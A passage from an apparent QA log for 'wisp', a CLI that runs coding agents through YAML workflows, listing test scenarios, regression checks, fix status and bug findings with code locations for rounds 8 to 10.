| 6 | Day-to-day edit loop: change a prompt in `.wisp/r8.wisp.yml`, `wisp run long` without `apply` | **GAP**: the old applied prompt ran, nothing says the file changed (finding 4) |
| 7 | CI script: `run tiny/cheap --wait --json` (stdout only), then `wisp wait <id>` / `--json` as the run hint says | PASS for `run --wait --json` (clean JSON, steps with `task` and `why`, exit 0/1). **GAP**: `wisp wait <run>` shows no step and `--json` prints the raw task row (finding 2) |
| 8 | YAML slips: `if:` without `${{ }}`, `tasks.lst`, `inputs.verion`, a self-need, a read without `needs`, `retries: -1`, `matrix: { agent: claude }`, `concurrency: 0`, `budget: 5`, `foreach` over a number, `contains()` in `if:`, `tasks.a.output.cuont` (schema has `count`) | PASS for names, self-need, missing `needs`, `retries`, `matrix`, foreach over a number (`gave a number, not a list` at run). **FAIL**: `budget: 5` / `{ dollars: 5 }` / `{ usd: "5" }` accepted and give no budget (finding 3). **GAP**: a field the schema doesn't have passes (finding 5); `contains()` → `',' isn't part of an expression` (finding 7) |
| 9 | Review gate: `en` (`judge` output `verdict` `enum: [APPROVE, REJECT]`, `score` 0–10, `files` strings) → `ship` if APPROVE, `redo` if REJECT; the agent says `verdict: "maybe"`, `score: 42`, `files: [1, 2]` | **FAIL**: `✓ judge`, both branches skipped, run `done`, exit 0 (finding 1) |
| 10 | Hung agent: `tmo` (`timeout: 1`, `retries: 1`, gated) | PASS: stopped at 60 s, retried, `✗ a it ran past its timeout` (2 attempts), `b` skipped, exit 1, no agent left |
| 11 | CI runs a factory: `"GFRUN do it" --factory gfac --wait` (review station gated); same with `itr` | **FAIL**: returns `[review]`, exit 0, after the build station while the factory is still running (finding 9, 2 of 2) |
| 12 | Stop one step by its id from `ls`: `wisp stop <long · a task>` | PASS: `a failed`, `b skipped`, run `failed`, `wait` exit 1 |
| 13 | Lead agent hears back: two `rel` runs from its MCP while it runs | PASS: one queued message per run with each step's state. Both read `the workflow rel ended done (…)` with no run id or inputs (finding 8) |

### Status (fix/wf-r9)

| Finding | Status |
|---|---|
| 1 `enum`, `minimum`/`maximum`, `items` unchecked | fixed: each fails the step like a wrong type |
| 2 `wisp wait <run>` shows nothing of the run | fixed: the same steps and reasons (and `--json` view) as `run --wait` |
| 3 a budget that isn't `{ usd: n }` means none | fixed: refused at validate |
| 5 an output field the schema doesn't declare | fixed: validate names the fields it has |
| 8 literal `<run>` in the restart note | fixed |
| 9 `--factory F --wait` returns after the first station | fixed: a factory still running isn't settled |
| 4, 6, 7, rest of 8 | open |

### Findings (round 8)

1. **bug, med**: an `output` schema's `enum`, `minimum`/`maximum` and `items` aren't checked, so a judge's bad verdict
   ends the run `done`.
   - `en.judge` output `{ verdict: { type: string, enum: [APPROVE, REJECT] }, score: { type: integer, minimum: 0,
     maximum: 10 }, files: { type: array, items: { type: string } } }`, all required. The answer `{"verdict":"maybe",
     "score":42,"files":[1,2]}` → `✓ judge`, `– ship … was false`, `– redo … was false`, `done`, exit 0. A review gate
     whose two branches are both skipped reads as a pass in CI.
   - Expected: a value outside `enum`, out of range, or a list item of the wrong type fails the step like a wrong type
     (retried with the reason). Code: `plugins/workflows/core/src/lib.rs:713` `missing_output` checks only the
     top-level `type` of each property.
2. **UX gap, med**: `wisp wait <run>`, the command `run` and `rerun` print, shows nothing of the run.
   - On a done `mx` run: `◌ mx (workflow) [review] <id>` / `ran with @… · from …`. On a failed `dbg` run: `[error]` and
     the same line, exit 1, with no failed step or why. `run --wait` prints every step's line and result.
   - `wisp wait <run> --json` prints the raw task row (`agent`, `ext`, `queue`, `mode: auto`, `state: running`,
     `timedOut`), not the run (`state`, `steps[].why`, `steps[].task`) that `run --wait --json` prints. A script that
     starts with `run --json` and waits with `wait <id> --json` must parse two shapes and can't find the failed step.
   - Expected: `wait` on a run task prints what `run --wait` prints, text and JSON. Code: `crates/wisp/src/scripted.rs`
     `wait_shown` → `shown` (a task's view) for a held run.
3. **bug, med**: a `budget` that isn't `{ usd: <number> }` is accepted and means no budget.
   - `budget: 5`, `budget: { dollars: 5 }` and `budget: { usd: "5" }` pass `validate` and `plan`; `run b5` → `done`,
     `workflows status --json` → `"budget": null`. `wisp workflows set bx … --budget 5` saves `budget 5`. The user who
     capped spend has no cap, and nothing says so.
   - Expected: refused at validate (`budget: { usd: 5 }`), as `retries: -1` is. Code: `WorkflowSpec.budget` is a bare
     `Value`; `plugins/workflows/core/src/lib.rs:365` reads `b.get("usd").as_f64()` and drops anything else.
4. **UX gap, med**: `wisp run <name>` runs the applied workflow even when `.wisp/` now says something else.
   - Changed `long.b`'s prompt to `LONGB3 edited not applied` in `.wisp/r8.wisp.yml`, then `wisp run long --wait` →
     `done`; the agent got `LONGB2 changed` (the applied one). Nothing printed. "Fix the YAML, run again" is the core
     loop, and the fix silently doesn't run.
   - Expected: from a folder whose `.wisp/` declares the workflow differently, say `long in .wisp/ differs from the
     applied one: wisp apply (or --formula .wisp/…)`, or refuse; `wisp plan` already computes the diff. Code: `wisp run`
     in `crates/wisp/src/tasks_cli.rs` (the workflow name path).
5. **UX gap, med**: a field the step's schema doesn't have passes `validate`, and reads empty.
   - `ty`: `a`'s schema is `{ count: integer }`; `b: if: ${{ tasks.a.output.cuont > 0 }}` and `c: prompt: n=${{
     tasks.a.output.cuont }}` → `✓ 1 resource`; at run `– b if: … was false`, `c` got `TYC n=`. Same for `${{
     tasks.try.output.length }}` on a matrix step (empty).
   - Expected: validate refuses a field outside a declared `properties` (`a's output has no cuont (count)`), as it does
     for `tasks.lst` and `inputs.verion`. Code: the expression check in `plugins/workflows/core/src/lib.rs` `check`.
6. **UX gap, low**: `wisp rerun <run>` runs the spec the old run had, even after `apply` changed it.
   - `long` changed (c removed, b's prompt changed) and applied; `rerun <old run>` → `(the workflow again)`, ran `a, b,
     c` with `LONGB`. Nothing says it's the old version. Code: `tasks_cli.rs:610` `rerun_workflow` sends `v.now`/`spec`.
   - Expected: say which one runs (`the spec it ran with; the workflow changed since: wisp run long for the new one`),
     or rerun the saved workflow with the run's inputs.
7. **missing feature, low**: `if:` has no string tests. `if: "${{ contains(tasks.a.output.text, 'done') }}"` → `✗
   tasks.b: ',' isn't part of an expression`. Checking an agent's text ("FAIL", a file name) needs `contains`/
   `startsWith`, and the error should say functions aren't supported and list the operators (the guide's line 103 does).
8. **UX gap, low**: assorted.
   - After a restart the run's note says `wisp workflows edit <run> --retry <step>` with a literal `<run>`, though it
     knows the id.
   - A run cut by a restart lists as `review` in `ls` (and isn't in `ls --state error`), while one stopped with
     `workflows stop` lists as `error`; both are `stopped`.
   - Two runs of one workflow send the lead identical headers (`the workflow rel ended done (…)`) with no run id or
     inputs.
   - An agent's `workflows_run { name: rel }` without inputs → `rel needs version=…` (CLI syntax; the agent passes
     `inputs: { version }`).
   - `wisp workflows set adhoc '{"tasks":{"a":{…}}}'` → `unknown field a`; the positional is the tasks map, and the
     message could say so.
   - `concurrency: 0` runs with no limit; only `workflows set --help` says so.
9. **bug, med**: `wisp "<prompt>" --factory <f> --wait` returns after the first station, exit 0.
   - `"GFRUN do it" --factory gfac --wait --timeout 40` (review station gated) → `◌ GFRUN do it [review]`, exit 0,
     while `ls` shows it `running` and `wisp wait <id>` then says `▦ gfac: ✓ build · ● review`, exit 124. Same with
     `itr` (build → checks → review). A CI job that runs a factory reads success before checks or review ran.
   - The same race as R6 #3: between stations the factory's task is briefly `review`, and `wait` takes that as ended.
   - Expected: `wait` (the launch's and `wisp wait`'s) ends only when `ext["wisp.factory"]` is over. Code:
     `crates/wisp/src/scripted.rs:214` `wait` (`settled(t)` ignores the factory state); `commands.rs:293`.

## Round 9 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 7e61d851, copied to `/tmp/wf9/bin/wisp`, port 4998, `HOME=/tmp/wf9/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; the server's fake agent reads
`FAKE_CREW_BLOCK_FILE=/tmp/wf9/block.json` (switched per scenario) and `FAKE_GATE=/tmp/wf9/gate`. Repo `/tmp/wf9/repo`
(origin the local bare `/tmp/wf9/remote.git`): `.wisp/wisp.yml` (factory `gfac`, workflows `en tiny long fe`) and
`.wisp/r9.wisp.yml` (`wt files par multi pick bud`); formulas outside it in `/tmp/wf9/f/*.yml`. The user's MCP is `wisp
mcp` (`/tmp/wf9/mcp.py`); the lead agent's calls go to `/api/mcp` with a running task's headers (`/tmp/wf9/hmcp.py`).
`x` is `/tmp/wf9/x` (the wrapper plus `[exit=N]`).

### Regression check

| Earlier finding | Now |
|---|---|
| R1 #1 folder, #2 retry a cut run | holds: steps in `/private/tmp/wf9/repo`; after a restart `workflows edit <run> --retry a` ran a → b, `done` |
| R1 #3 / R8 #3 budget | holds: `– c the run's budget ($0.015) is spent`, exit 1; `budget: { dollars: 5 }`, `{ usd: "5" }`, `--budget 5` refused (`write { usd: <dollars> }`) |
| R1 #13 unknown input, stray words | holds: `tiny has no input wh: it takes who=…` (1), `takes name=value inputs, not "extra words"` (2) |
| R2 #5 `reply <run>` | holds: refused, names edit/stop/rerun |
| R2 #11 `workflows remove nosuch` | holds |
| **R4 #11 not-found exits / wording** | **partly open**: `status`/`stop`/`edit nosuch` exit 4 with plain wording, but `wisp workflows run --name nosuch` → exit 1 and agent wording (`pass \`spec\` … workflows.list has yours, workflows.starters …`), and `workflows set zz --tasks '{a:'` still says `invalid type: string "{a:", expected a map` (finding 2) |
| R6 #1 required, R7 #2 types / R8 #1 enum, range, items | holds: `✗ judge its output lacks files as a list of a text, score within its minimum and maximum, verdict as one of APPROVE, REJECT`, `ship` skipped, exit 1; a good answer runs `ship` |
| R6 #2 `.text` | holds: `TINYB got All done.` |
| R7 #1 `if:` per foreach item | holds: `– each[2] if: ${{ item != 'skip' }} was false`, others ran |
| R7 #7 `ls --state error` | holds |
| R8 #2 `wisp wait <run>` | holds: step lines and reasons, exit 1; `--json` is the run's view (`steps[].out`, `why`) |
| R8 #5 a field the schema lacks | holds: `a's output has no cuont (its schema says count)` (but see finding 5: other paths after the step still pass) |
| R8 #8 literal `<run>` | holds: the restart note names the run's id |
| **R8 #9 `--factory F --wait`** | **regressed / not fixed on this path** (finding 1): returns `[review]`, exit 0, in 0 s; `wisp wait <id>` is fixed |

Still open and seen again: R1 #8 (a step's output carries no task, worktree or branch — also for a single
`worktree: true` step: `${{ tasks.fix.output.task }}` reads empty and the next step runs in the main checkout, so it can't
see the fix; `two-ways`' `pick` the same), R1 #18 (a stopped step shows `failed`), R3 (`wisp workflows run tiny` →
`doesn't take "tiny" here`), R5 (`it ended error` gives no reason: `agent: ${{ inputs.agent }}` with `agent=cluade`),
R5 #11 (`workflows edit` prints `ok true` / `said … workflows_status says …`), R6 #11 (type errors print twice:
`needs: a`), R1 #7 (`matrix: { agent: [claude, cluade] }` passes validate), R8 #8 (lead messages carry no run id).

### Scenarios

| # | Persona: scenario | Result |
|---|----------|--------|
| 1 | Fixer: `wt` (`fix` with `worktree: true` → `check` reads `${{ tasks.fix.output.text }}`) | **GAP** (R1 #8, still open): `fix` edited `math.js` in `~/.wisp/worktrees/repo-…` (uncommitted, branch `wisp/wt-fix-…`); `check` ran in the main checkout; nothing in `run --wait`, `status --json` or the output names the worktree or branch |
| 2 | Per-file fan-out from the CLI: `files` (`inputs: { files: [] }`, `foreach: ${{ inputs.files }}`), `wisp run files 'files=["a.js","b.js"]'`, `files=a.js,b.js` | **FAIL**: `✗ each foreach: ${{ inputs.files }} gave a text, not a list`, exit 1, both forms; the same via `workflows run --inputs '{"files":[…]}'` and MCP works (finding 3) |
| 3 | Limit parallel agents, stop, rerun: `par` (`concurrency: 2`, 3 gated steps → `d`), `wisp stop <run>`, `rerun <run> --wait` | PASS for the limit (2 running, `c` waiting), stop (`a`, `b` stopped, no agent left, `wait` exit 1) and rerun (done). **GAP**: `rerun --wait` prints a `Reruns` table, no step or why; `--json` another shape (finding 4) |
| 4 | Multi-prompt step and agent picked by input: `multi` (`steps: [..]`), `pick agent=codex` | PASS: `MULTI0`, `MULTI1`, `MULTI2` in one task; codex ran. `agent=cluade` → `it ended error` (R5, open) |
| 5 | Spend cap then raise it: `bud` (`budget: { usd: 0.015 }`, three $0.01 steps), `workflows edit <run> --budget '{"usd":1}' --retry c` | PASS: `c` left out by the budget, exit 1; after the edit `c` ran, `done` |
| 6 | YAML slips: `needs: a`, `agent: cluade`, no `prompt`, `timeout: "5m"`, `retries: "2"`, a duplicate step key, a bad indent, `n = 2`, `task.a…`, `tasks.a.outputs.n`, `tasks.a.result`, `steps:` for `tasks:`, an output schema with `type: int` and `required: [m]` | PASS for most (each named, with a fix). **FAIL**: `tasks.a.outputs.n` and `tasks.a.result` pass validate and read empty (finding 5); the output schema's own mistakes pass and the step can never succeed (finding 6); the duplicate key says `set DuplicateKeyPolicy in Options if acceptable` (finding 9) |
| 7 | User's harness over `wisp mcp`: `workflows_run {name: files, inputs: {files: [..]}}`, `workflows_status`, then `workflows_run en` + `wisp_wait` | PASS for run/status (list input works here). **GAP**: `wisp_wait` on the run says `en (workflow) [error] <id>`, no failed step or why (finding 7) |
| 8 | Change and re-apply: rename `check` → `verify`, drop `pick`, `plan`, `apply`, `apply --prune` | PASS: the rename shows as a change, `pick` as `no longer declared here: --prune removes them`, prune removes it |
| 9 | CI script: `run tiny wh=x --json`, `run long --wait --timeout 3 --json`, `workflows status nosuch --json`, then find the last run (`workflows status last`, `workflows status tiny`, `wisp wait last`) | PASS for exits (1, 124 with `{"timedOut":true…}`, 4; errors on stderr). **GAP**: `last` and a workflow's name aren't runs to `workflows status/stop/edit`; `wait last` takes the newest step (finding 8) |
| 10 | Lead agent: `workflows_run` a spec with a typo (`output.itms`), then the fixed spec, then `files` with a list | PASS: the typo refused naming `items`; both runs ran and queued a message each. Nits: `the workflow workflow`, fan-out lines carry no item (finding 9) |
| 11 | Optional lint that fails: `op` (`lint` `optional: true` with a bad agent, `report` `if: ${{ tasks.lint.state == 'failed' }}`) | PASS: run `done`, exit 0, `report` got `st=failed`. `tasks.<step>.state` is in no user doc (finding 9) |
| 12 | Raise concurrency mid-run: `par` gated, `workflows edit <run> --concurrency 3` | PASS: `c` started at once, all done |
| 13 | CI runs a factory and waits: `"GFRUN do it" --factory gfac --wait --timeout 15` (review gated), three times | **FAIL**: `[review]`, exit 0, 0 s each, factory still `running` (finding 1) |

### Status (fix/wf-r10)

| Finding | Status |
|---|---|
| 1 `--factory F --wait` on launch returns at once (regression of R8 #9) | fixed: a launch waits for its factory to say where it stands; `starting` isn't settled (verified: exit 3 at the spec approval) |
| 3 `wisp run` can't pass a list input | fixed: a JSON list or object after `=` is read as JSON |
| 4 `rerun <run> --wait` shows no steps | fixed: followed like `run --wait` |
| 5 `tasks.a.outputs.n`, `tasks.a.result` pass validate | fixed: a step gives `.output`, `.state`, `.task` |
| 6 the output schema itself isn't checked | fixed: required fields it doesn't list, types that aren't ones |
| 9 "a list of a text" | fixed: "a list of texts" |
| 2, 7, 8, rest of 9 | open |

### Findings (round 9)

1. **bug, high (regression of R8 #9)**: `wisp "<prompt>" --factory <f> --wait` returns at once, exit 0.
   - `x "GFRUN1 do it" --factory gfac --wait --timeout 15` (review station gated) → `◌ launched: … — waiting…` /
     `◌ GFRUN1 do it [review] <id>`, exit 0, in 0 s; three runs alike. `ls` then shows the factory task `running` and
     `x wait <id> --timeout 10` right after → `▦ gfac: ✓ build · ● review`, exit 124 (that path is fixed).
   - Likely: the launch waits straight after `runtime.create`, when the row the wait's topic delivers has a settled state
     and no `ext["wisp.factory"]` yet, so `settled()` (`crates/wisp/src/scripted.rs:148`, which only refuses
     `wisp.factory.state == running`) says ended. `commands.rs:300` `sc::wait` → `attach::until_seen`.
   - Expected: a task launched with `--factory` isn't settled until its factory state is present and over.
2. **UX gap, low (R4 #11 not fully fixed)**: `wisp workflows run --name nosuch` → `no workflow named nosuch (pass \`spec\`
   to run one written now; workflows.list has yours, workflows.starters the prebuilt ones)`, exit 1 (the others exit 4,
   and that's the agent's wording); `workflows set zz --tasks '{a:'` → `invalid type: string "{a:", expected a map`.
3. **missing feature, med**: no way to give a list (or object) input from `wisp run`.
   - `files` declares `inputs: { files: [] }` and fans out over it. `x run files 'files=["a.js","b.js"]' --wait` and
     `files=a.js,b.js` → `✗ each foreach: ${{ inputs.files }} gave a text, not a list`, exit 1. The same list through
     `workflows run --inputs '{"files":[…]}'` or MCP runs `each[1]`, `each[2]`.
   - Expected: `k=v` parsed as JSON when it is (or when the input's default is a list/object), or a comma list for a list
     input; at least the error should say how to pass one. Code: `crates/wisp/src/tasks_cli.rs:655` `kv.insert(k,
     json!(v))` (always a string).
4. **UX gap, med**: `wisp rerun <run> --wait` doesn't show the run as `run --wait` does.
   - Failed `en` run: `x rerun <run> --wait` → `◌ <old> → <new> (the workflow again)` / `Reruns` / `<old> workflow error
     <new>`, exit 1: no failed step, no why. `--json` → `[{"id","of","state":"review","timedOut","workflow":true}]`, not
     the run's view (`state: done|failed`, `steps[].why`) that `run --wait --json` and `wait <run> --json` print.
   - Expected: a workflow rerun waited on prints `ended_run` (text and JSON). Code: `tasks_cli.rs:580` (the Reruns table),
     `rerun_workflow` (`:610`).
5. **bug, med**: an expression path after `tasks.<step>.` other than `output…`/`state` passes validate and reads empty.
   - `/tmp/wf9/f/s5b.yml`: `prompt: "S5E n=${{ tasks.a.outputs.n }} r=${{ tasks.a.result }}"` → `✓ 1 resource`; the
     agent got `S5E n= r=`. (R8 #5's fix only covers fields under `output` with a schema.)
   - Expected: `tasks.a.outputs.n: a step has output and state (did you mean output?)`. Code:
     `plugins/workflows/core/src/lib.rs:103` `(Some("tasks" | "inputs" | "matrix"), _) => {}` accepts any third segment.
6. **UX gap, med**: a step's `output` schema isn't checked itself, so a step that can never pass is accepted.
   - `/tmp/wf9/f/s8b.yml`: `output: { type: object, properties: { n: { type: int } }, required: [m] }` → validate `✓`;
     run → `✗ a its output lacks m`, exit 1 (every retry would fail the same way, since the prompt asks for that schema);
     `type: int` (not a JSON Schema type) is silently no check.
   - Expected: validate refuses `required` names not in `properties` and unknown `type`s (`int: did you mean integer?`).
     Code: the same `check` in `plugins/workflows/core/src/lib.rs`.
7. **UX gap, low–med**: MCP `wisp_wait` on a run says only its state.
   - From `wisp mcp`: `workflows_run {name: en}` then `wisp_wait {id: <run>}` → `en (workflow) [error] <id>`. The CLI's
     `wisp wait <run>` (R8 #2) prints each step and why; the user's harness gets neither and must call `workflows_status`
     and dig `steps[].why`.
   - Expected: the same step lines as `wisp wait <run>`. Code: `crates/wisp/src/mcp_tasks.rs` (`wisp_wait`).
8. **UX gap, low**: a script can't name "the last run" or a run by its workflow.
   - `x workflows status last` → `no workflow run last (no task last)`, exit 4 (also `stop last`, `edit last`), though
     `wait/show last` take `last`; `wisp wait last` then waits on the newest *step* (`long · a`), not the run.
     `workflows status tiny` → `no task tiny`: could say `tiny is a workflow: wisp ls --workflow tiny lists its runs`.
   - Code: `plugins/workflows/host/src/run.rs:936` (status), `edit.rs:128`; the CLI could resolve `last` first.
9. **UX gap, low**: assorted.
   - A duplicate step key: `YAML: line 6, column 7: duplicate mapping key: a, set DuplicateKeyPolicy in Options if
     acceptable` (the parser's advice to its programmer). `plugins/resources/core/src/formula.rs:69`.
   - `its output lacks files as a list of a text` (for `items: { type: string }`): "a list of texts".
   - Fan-out lines count from 1 (`each[1]`) while the step's `${{ index }}` is 0 (`FEEACH a #0`).
   - `${{ tasks.<step>.state }}` works (`'failed'` for an optional step that failed) but only `expr.rs`'s comment says so;
     `workflows run --help` and the README list `output` only.
   - A spec run by an agent without a name is told as `the workflow workflow` (`Started the workflow workflow (2 steps)`,
     `the workflow workflow ended done`); its fan-out lines (`do[1] [done]`) don't say which item.
   - `apply --prune`: `removes the workflow pick: its steps run agents in the folder it's run from (a)`.

## Round 10 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at b4e46394, copied to `/tmp/wf10/bin/wisp`, port 4999, `HOME=/tmp/wf10/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; the server's fake agent reads
`FAKE_CREW_BLOCK_FILE=/tmp/wf10/block.json` (switched per scenario), `FAKE_GATE=/tmp/wf10/gate` and `FAKE_SAY`. Repo
`/tmp/wf10/repo` (origin the local bare `/tmp/wf10/remote.git`) with round 9's `.wisp/` files; new formulas in
`/tmp/wf10/f10/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf10/mcp.py`); the lead agent's calls go to `/api/mcp` with a
running task's headers (`/tmp/wf10/hmcp.py`). `x` is `/tmp/wf10/x` (the wrapper plus `[exit=N]`).

### Regression check

| Earlier finding | Now |
|---|---|
| R9 #1 `--factory F --wait` | holds: gated review → `▦ gfac: ✓ build · ● review`, exit 124 after 15 s; open gate → `✓ build · ✓ review`, exit 0; a rejecting factory → `[error]`, exit 1, `--json` exit 1 |
| R9 #3 list input from `wisp run` | holds for JSON: `files='["a.js","b.js"]'` → `each[1]`, `each[2]`, done. `files=a.js,b.js` still starts a run that fails at `foreach … gave a text` (R6 #4b, open) |
| R9 #4 `rerun <run> --wait` | holds: step lines and `done`/`failed`; `--json` is the run's view. Nit: the header reads `◌ workflow the workflow again: <id>` (finding 6) |
| R9 #5 `tasks.a.outputs.n`, `tasks.a.result` | holds with `validate -f`: `reads nothing: a step gives tasks.a.output (.output.<field>), .state and .task` (but see finding 1: `validate --formula F` checks something else) |
| R9 #6 output schema checked | holds: `requires m, which its properties don't list`, `type int isn't one (string, number, …)` |
| R9 #9 "a list of texts" | holds |
| R8 #2 `wait <run>` (user's run) | holds: step lines, exit 1. **Not on an agent's run** (finding 3) |
| R7 #1 `if:` per foreach item, R6 #2 `.text`, R7 #7 `ls --state error`, R1 #13 unknown input / stray words | hold |

Still open and seen again: R2 #9 (an input written GitHub-Actions style, `version: { description: …, required: true }`,
validates and is a default: the agent got `REL {"description":"the version to cut","required":true}`; `notes: { default:
none }` gave `{"default":"none"}`), R6 #4b (`n=abc` for `n: 2`, `files=a.js,b.js` for `files: []`, and MCP `{"files":
"a.js,b.js"}` all start a run), R7 #8 (`ls --workflow en --json`: the step row comes first and the run row has no marker
but its title), R8 #4 (an edited, unapplied `.wisp/` runs the applied spec silently; a workflow declared in `.wisp/` but
not applied gets `no declared task, recipe or workflow named fresh` plus the usage, exit 2), R9 #2 (`workflows edit
--add '{c: {prompt: x}}'` → `invalid type: string …, expected a map`), R9 #7 (`wisp_wait` on a run), R9 #8 (`workflows
status tiny|last` → `no task`), R5 #11 (`workflows edit` prints `ok true` / `workflows_status says …`), R6 #11 (unknown
fields print twice: `workflows.review.input: unknown field (fields: …)` and `unknown field \`input\`, expected one of …`).

### Scenarios

| # | Persona: scenario | Result |
|---|----------|--------|
| 1 | Newcomer writes `review` with slips: `input:`, `need:`, `when:`, `outputs:`, `needs: judge`, `optional: "true"`, `retries: -1`, `timeout: 5m`, `foreach: [a, b]`, `matrix: { agent: claude }`, `if: "${{ x }} == true"` | PASS: each named. Nits: no "did you mean" for `need`/`when`/`outputs`; `timeout: 5m` → `should be integer`, not "minutes"; `foreach: [a, b]` → `should be string`, no way to fan out over a literal list said |
| 2 | Typed inputs from the CLI: `typed` (`n: 2`, `dry: false`, `tag: v1`), `run typed n=10 dry=true tag=v2`, `dry=no`, `dry=yes n=4.5`, `n=abc` | PASS for the values (numbers compare, `no`/`false`/`0` are false). `n=abc` accepted (R6 #4b, open) |
| 3 | Release with a described, required input: `rel` (`version: { description, required: true }`, `notes: { default }`, `channel: ~`) | **FAIL** (R2 #9, open): only `channel` required; `version`/`notes` are object defaults. **GAP**: nothing in the CLI shows a workflow's inputs or description (finding 5) |
| 4 | Fix and retry: `rt` (`judge` `retries: 1`, schema `verdict`), answer with no output, then fix it and `workflows edit <run> --retry judge` | PASS: 2 attempts, then `failed`; the retry ran `judge` → `ship`, done |
| 5 | Share a workflow: `export workflow.rel` / `export workflow.tiny workflow.en` → `validate -f`, `plan -f` | PASS: `✓`, `2 unchanged` |
| 6 | User's harness over `wisp mcp`: `workflows_run rel` (missing / unknown input), `files` with a text, `long` + `workflows_status` + `workflows_stop` | PASS for refusals (`rel needs channel=…`, `no input bogus: it takes …`) and stop (`stopped`, `a` `why: stopped`). `files: "a.js,b.js"` starts a run that fails (R6 #4b) |
| 7 | CI script: `run en --wait --json` → `.steps[].out`, `run tiny --json`, launch flags on `run <workflow>` (`-d`, `--agent codex`, `--model opus`, `--worktree`, `--project`, `--quiet`, `--timeout`) | PASS for JSON. **FAIL**: `--agent codex` / `--model opus` accepted and ignored (claude ran); `-d`, `--worktree`, `--quiet` refused as `takes name=value inputs, not "-d"` (finding 2) |
| 8 | CI waits on a rejecting factory: `rej` (review says neither APPROVE nor CHANGES, `loop.max: 2`), `--wait`, `--wait --json`, `--factory nosuch` | PASS: `✗ review · The review gave no verdict after 2 rounds…`, exit 1 (text and JSON); `no factory named nosuch: factories has default, gfac, rej` |
| 9 | Fan out over objects and gather: `objs` (`jobs` a list of `{file, owner}`, `${{ item.file }}`, `sum` reads `${{ tasks.each.output }}`) | PASS: `file=a.js owner=amy`, `sum` got the JSON list and `[0].output.text` |
| 10 | Lead agent: `workflows_run tiny` with inputs, a spec with `inputs` but none declared, then declared, `long` + `workflows_edit --add c`, then the user runs `wisp wait <that run>` | PASS for the agent (`inputs.x names no input`, the declared one ran, `c` added and ran). **FAIL**: `wisp wait <agent's run>` prints `workflow run <id>: done` only, and `--json` prints the same text (finding 3) |
| 11 | Step timeout: `tmo` (`slow` `timeout: 1`, gated for ever → `after`), `run --wait --timeout 100` | PASS: after ~60 s `✗ slow it ran past its timeout`, `– after a task it needs failed`, exit 1 |
| 12 | Edit `.wisp/`, run before `apply`: a new `fresh`, and `tiny`'s prompt changed | **GAP** (R8 #4, open): `fresh` → `no declared … workflow named fresh` + usage, exit 2; `tiny` ran the old prompt. `run fresh --formula .wisp/r9.wisp.yml` works; `--formula .wisp` → `is a folder, not a file` |
| 13 | Same workflow name in two `.wisp` files | PASS: `workflow.tiny is declared twice: dup.wisp.yml:3 and wisp.yml:13` |
| 14 | Agent answers the wrong shape: `en` with `"APPROVE"` (a text), `verdict: approve`, `score: "7"` | PASS (each fails the step). Nit: `lacks verdict` when it was a text or had another value; the value given isn't shown (finding 6) |
| 15 | Check a formula file before using it: `validate --formula f.yml`, `plan --formula f.yml`, `validate f.yml`, `validate -f f.yml` | **FAIL**: `--formula` is ignored, the folder is checked (`✓ 11 resources`, exit 0) for a file with two errors (finding 1); `validate f.yml` points to `export` |

### Status (fix/wf-r11)

| Finding | Status |
|---|---|
| 1 `validate`/`plan`/`apply --formula F` checked the folder; `validate f.yml` pointed at export | fixed: `--formula F` reads F as `-f F`; a file name points at `-f` |
| 2 `run <wf> --agent/--model` ignored; `-d` misread | fixed: refused with why (steps name their agents); `-d` passes |
| 3 `wisp wait <agent run>` one line, no `--json` | fixed: steps and why, `--json` the run's view |
| 6 "workflow the workflow again"; "lacks verdict" for a wrong value | fixed: the workflow's name; "needs verdict as one of … (it gave …)" |
| 4, 5, rest of 6 | open |

### Findings (round 10)

1. **bug, med**: `wisp validate|plan|apply --formula F` ignore `F` and work on `.wisp/`.
   - `x validate --formula ../f/s8b.yml` → `✓ 11 resources in /private/tmp/wf10/repo/.wisp`, exit 0, for a file whose
     `validate -f` gives 2 errors (exit 1). `plan --formula ../f/s8b.yml` → `0 to add … 11 unchanged`. `--formula F` is
     how `wisp run <name> --formula F` takes the same file, so the user reads "✓" as their file being fine.
   - `x validate ../f/s8b.yml` → `works on the whole folder; it takes no ../f/s8b.yml. To work on one: wisp export
     <kind>.<name>`: a path should point at `-f`.
   - Expected: `--formula F` read as `-f F` there (or refused: `validate checks a file with -f F`); a word that is a path
     → `to check a file: wisp validate -f ../f/s8b.yml`. Code: `code::opts` collects `o.formulas`
     (`crates/wisp/src/code.rs:148`), used only by `run`/history (`tasks_cli.rs:382`, `history_cli.rs:48`);
     `folder_words` (`crates/wisp/src/main.rs:799`).
2. **bug, med**: launch flags on `wisp run <workflow>` are ignored or refused with the wrong reason.
   - `x run tiny --agent codex` and `--model opus` start the run; both steps ran on claude with no model flag
     (`rec/codex.jsonl` absent), nothing said.
   - `x run tiny -d`, `--worktree`, `--quiet` → `wisp run tiny takes name=value inputs, not "-d"`, exit 2 (`-d` is the
     usual "don't wait", which is what `run` already does).
   - Expected: `--agent/--model/--effort/--mode` either override the steps (as `--agent` does before `rerun`, r44) or are
     refused (`a workflow's steps name their agents: agent: ${{ inputs.agent }}`); `-d` accepted (it is the default);
     other flags refused as flags (`run <workflow> doesn't take --worktree: a step takes worktree: true`). Code:
     `run_named` (`crates/wisp/src/tasks_cli.rs:654`) reads only `f.cwd`; the `rest` refusal (`:669`).
3. **bug, med**: `wisp wait <run>` on an agent's run (kept on its task) prints one line and ignores `--json`.
   - A lead agent's `workflows_run long` + `workflows_edit --add c`; `x wait <run>` → `workflow run <id>: done`; `x wait
     <run> --json` → the same text. `workflows status <run>` shows `a b c done`. A user's run prints each step and why
     (R8 #2), and `--json` its view.
   - Expected: the same as `ended_run` (step lines, notes, `--json` the run's view), and a failed step's why. Code:
     `wait_run` (`crates/wisp/src/scripted.rs:199`), which prints `workflow run {id}: {state}` instead of `ended_run`.
4. **UX gap, med**: `wisp ls --workflow <name> --json` doesn't tell a run from its steps, so "rerun the last run" hits a
   step.
   - `w ls --workflow en --json | jq '.[0].id'` gave the `en · judge` step (newest); `rerun <it> --wait` then started a
     stand-alone `ENJUDGE` task, `(as it ran)`, outside any run, exit 0 (`[review]`), with no note that it was a
     workflow's step. The run row has no field saying it is a run (only `title: "en (workflow)"`); a step has
     `lineage.workflowRun`.
